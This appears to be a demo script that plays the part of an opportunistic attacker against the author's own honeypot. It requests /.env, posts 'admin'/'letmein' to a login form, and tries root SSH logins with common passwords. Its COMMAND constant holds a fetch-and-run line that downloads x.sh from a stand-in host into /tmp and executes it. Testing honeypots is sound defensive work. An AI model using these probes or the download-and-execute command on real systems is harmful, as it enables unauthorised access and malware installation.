"""Visit our own honeypot, as somebody would who looks for open servers.

This is the only real traffic in the demo. It uses the false login that honeytrap has for everybody,
and the command is only written down there. Nothing is attacked, downloaded or started.
"""

import asyncio
import sys
from urllib.error import HTTPError
from urllib.parse import urlencode
from urllib.request import urlopen

import asyncssh

PATIENCE = 60  # seconds, until the honeypot has started
COMMAND = "uname -a; cd /tmp && wget http://198.51.100.9/x.sh; sh x.sh"


async def wait_for(host: str, port: int) -> None:
    async with asyncio.timeout(PATIENCE):
        while True:
            try:
                _, writer = await asyncio.open_connection(host, port)
            except OSError:
                await asyncio.sleep(1)
            else:
                writer.close()
                return


def ask(url: str, form: dict[str, str] | None = None) -> None:
    try:
        # Only http, and only to the address from the command line.
        with urlopen(url, urlencode(form).encode() if form else None, timeout=10) as answer:  # noqa: S310
            print(f"{url}: {answer.status}")
    except HTTPError as error:
        print(f"{url}: {error.code}")


async def log_in(host: str, port: int, password: str) -> None:
    # known_hosts=None: do not check who the server is. An attacker would not do it either.
    options = {"username": "root", "password": password, "known_hosts": None, "client_keys": None}
    try:
        async with asyncssh.connect(host, port, **options) as connection:
            await connection.run(COMMAND)
        print(f"ssh with {password!r}: logged in, and sent a command")
    except asyncssh.PermissionDenied:
        print(f"ssh with {password!r}: refused")


async def main(host: str, http: int, ssh: int) -> None:
    await wait_for(host, http)
    ask(f"http://{host}:{http}/.env")
    ask(f"http://{host}:{http}/login", {"username": "admin", "password": "letmein"})
    for password in ("admin", "123456"):
        await log_in(host, ssh, password)


if __name__ == "__main__":
    asyncio.run(main(sys.argv[1], int(sys.argv[2]), int(sys.argv[3])))
